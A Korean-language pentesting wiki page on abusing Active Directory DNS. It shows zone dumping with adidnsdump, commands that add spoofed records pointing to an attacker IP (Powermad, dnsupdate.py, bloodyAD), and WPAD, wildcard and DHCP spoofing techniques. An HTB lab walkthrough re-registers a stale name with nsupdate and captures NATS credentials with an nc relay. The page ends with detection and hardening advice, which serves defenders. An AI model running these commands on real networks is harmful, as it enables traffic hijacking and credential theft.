# <span class="translation-source-anchor" id="ad-dns-records"></span>AD DNS 레코드

{{#include ../../banners/hacktricks-training.md}}

기본적으로 Active Directory의 **모든 사용자**는 도메인 또는 포리스트 DNS 영역의 **모든 DNS 레코드를 열거**할 수 있습니다. 이는 영역 전송과 유사합니다(AD 환경에서 사용자는 DNS 영역의 하위 개체 목록을 볼 수 있습니다).

이 도구 [**adidnsdump**](https://github.com/dirkjanm/adidnsdump)를 사용하면 내부 네트워크 정찰을 위해 영역의 **모든 DNS 레코드**를 **열거**하고 **내보낼** 수 있습니다 할 수 있습니다.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  adidnsdump v1.4.0(2025년 4월)에는 JSON/Greppable(`--json`) 출력, 멀티스레드 DNS 확인, LDAPS 바인딩 시 TLS 1.2/1.3 지원이 추가되었습니다.  

자세한 내용은 [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>을 참조하세요.

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>레코드 생성/수정(ADIDNS 스푸핑)

기본적으로 **인증된 사용자** 그룹에는 영역 DACL에서 **하위 개체 만들기** 권한이 있으므로 도메인 계정(또는 컴퓨터 계정)은 누구나 추가 레코드를 등록할 수 있습니다. 이는 트래픽 하이재킹, NTLM 릴레이 강제 또는 도메인 전체 침해에 악용될 수 있습니다.

### <span class="translation-source-anchor" id="powermad--invoke-dnsupdate-powershell"></span>PowerMad / Invoke-DNSUpdate(PowerShell)

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py(Python)

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*(dnsupdate.py는 Impacket ≥0.12.0에 포함되어 있습니다)*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>일반적인 공격 기법

1. **와일드카드 레코드** – `*.<zone>`는 AD DNS 서버를 LLMNR/NBNS 스푸핑과 유사한 기업 전체의 응답자로 만듭니다. 이를 악용해 NTLM 해시를 수집하거나 LDAP/SMB로 릴레이할 수 있습니다. (WINS 조회를 비활성화해야 합니다.)<sup>[[1]](#references)</sup>    
2. **WPAD 하이재킹** – `wpad` 레코드(또는 공격자 호스트를 가리키는 **NS** 레코드)를 추가해 Global-Query-Block-List를 우회하고 아웃바운드 HTTP 요청을 투명하게 프록시하여 자격 증명을 수집합니다. Microsoft는 와일드카드/DNAME 우회 취약점을 패치했지만(CVE-2018-8320), **NS 레코드는 여전히 작동합니다**.<sup>[[1]](#references)</sup>    
3. **오래된 항목 탈취** – 이전에 워크스테이션이 사용하던 IP 주소를 차지하면 연결된 DNS 항목이 계속 이름을 확인하므로, DNS를 전혀 건드리지 않고도 리소스 기반 제한 위임이나 Shadow Credentials 공격을 수행할 수 있습니다.    
4. **DHCP → DNS 스푸핑** – 기본 Windows DHCP+DNS 배포 환경에서는 같은 서브넷의 인증되지 않은 공격자가 위조된 DHCP 요청을 보내 동적 DNS 업데이트를 유발함으로써 기존 A 레코드(도메인 컨트롤러 포함)를 덮어쓸 수 있습니다(Akamai “DDSpoof”, 2023).  이를 통해 Kerberos/LDAP에 대한 중간자 공격이 가능해지며 도메인 전체 장악으로 이어질 수 있습니다.<sup>[[2]](#references)</sup>    
5. **Certifried(CVE-2022-26923)** – 제어하는 컴퓨터 계정의 `dNSHostName`을 변경하고, 일치하는 A 레코드를 등록한 다음 해당 이름으로 인증서를 요청해 DC를 가장합니다. **Certipy**나 **BloodyAD** 같은 도구를 사용하면 이 과정을 완전히 자동화할 수 있습니다.  

[직렬화된 대상 정보](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073)가 포함된 AD DNS 레코드는 조건부 릴레이 체인의 일부가 될 수 있습니다. 호출자에게는 레코드 생성 권한, 대상 컴퓨터가 해당 이름으로 인증하도록 유도하는 강제 경로, 그리고 그 결과로 발생한 인증을 수락하는 릴레이 대상이 필요합니다. 대상 프로토콜은 별도로 평가해야 합니다. 수신 연결에서 SMB 서명이 활성화되어 있다고 해서 HTTPS WinRM 대상이 릴레이를 수락하는지 여부가 결정되는 것은 아닙니다. 패치 수준, 이름 처리 방식, 확장 보호 및 서비스 구성에 따라 결과가 달라질 수 있습니다.

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>오래된 동적 레코드를 통한 내부 서비스 하이재킹(NATS 사례 연구)

동적 업데이트가 인증된 모든 사용자에게 허용되어 있으면 **등록이 해제된 서비스 이름을 다시 등록해 공격자 인프라를 가리키도록 설정할 수 있습니다**. Mirage HTB DC에서는 DNS 청소 후 호스트 이름 `nats-svc.mirage.htb`이 노출되어, 권한이 낮은 사용자라면 누구나 다음 작업을 할 수 있었습니다:<sup>[[3]](#references)</sup>

1. **레코드가 없는지 확인**하고 `dig`로 SOA를 알아냅니다:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **레코드를 다시 생성**해 자신이 제어하는 외부/VPN 인터페이스를 가리키도록 합니다:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **평문 서비스를 사칭**합니다. NATS 클라이언트는 자격 증명을 보내기 전에 `INFO { ... }` 배너 하나를 받을 것으로 예상하므로, 실제 브로커의 정상 배너를 복사하기만 해도 비밀 정보를 탈취할 수 있습니다:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

하이재킹된 이름을 확인하는 모든 클라이언트는 JSON `CONNECT` 프레임(`"user"`/`"pass"` 포함)을 리스너에 즉시 노출합니다. 공격자 호스트에서 공식 `nats-server -V` 바이너리를 실행하거나, 로그 마스킹을 비활성화하거나, Wireshark로 세션을 엿보기만 해도 동일한 평문 자격 증명을 얻을 수 있습니다. TLS가 선택 사항이었기 때문입니다.

4. **탈취한 자격 증명으로 피벗**합니다. Mirage에서는 훔친 NATS 계정으로 JetStream에 접근할 수 있었으며, 이를 통해 재사용 가능한 AD 사용자 이름과 비밀번호가 포함된 과거 인증 이벤트가 노출되었습니다.

이 패턴은 보호되지 않은 TCP 핸드셰이크(HTTP API, RPC, MQTT 등)에 의존하는 모든 AD 통합 서비스에 적용됩니다. DNS 레코드를 하이재킹하면 공격자가 곧 서비스가 됩니다.
브로커 측 열거 및 보존 메시지 작업 흐름은 [NATS / JetStream 침투 테스트](../../network-services-pentesting/4222-pentesting-nats.md)를 참조하세요.

---

## <span class="translation-source-anchor" id="detection--hardening"></span>탐지 및 보안 강화

* 중요한 영역에서 **인증된 사용자**의 *모든 하위 개체 만들기* 권한을 거부하고, DHCP 전용 계정에 동적 업데이트를 위임합니다.
* 동적 업데이트가 필요한 경우 영역을 **보안 전용**으로 설정하고 DHCP에서 **이름 보호**를 활성화해 소유자 컴퓨터 개체만 자신의 레코드를 덮어쓸 수 있도록 합니다.
* DNS 서버 이벤트 ID 257/252(동적 업데이트), 770(영역 전송) 및 `CN=MicrosoftDNS,DC=DomainDnsZones`에 대한 LDAP 쓰기를 모니터링합니다.
* 의도적으로 무해한 레코드를 만들거나 전역 쿼리 차단 목록을 사용해 위험한 이름(`wpad`, `isatap`, `*`)을 차단합니다.
* DNS 서버를 최신 패치 상태로 유지합니다. 예를 들어 RCE 취약점 CVE-2024-26224 및 CVE-2024-26231은 **CVSS 9.8**에 도달했으며 도메인 컨트롤러를 원격으로 공격할 수 있습니다.  



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [ADIDNS 재조명 - WPAD, GQBL 등](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/) (2018년, 와일드카드/WPAD 공격의 사실상 표준 참고 자료)
- [2] [DHCP DNS 동적 업데이트 악용을 통한 DNS 레코드 스푸핑](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp) (2023년 12월)
- [3] [HackTheBox Mirage: NFS 정보 유출, 동적 DNS 악용, NATS 자격 증명 탈취, JetStream 비밀 정보 및 Kerberoasting 연쇄 공격](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [영역에 진입하기: adidnsdump를 사용해 Active Directory DNS 덤프하기](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
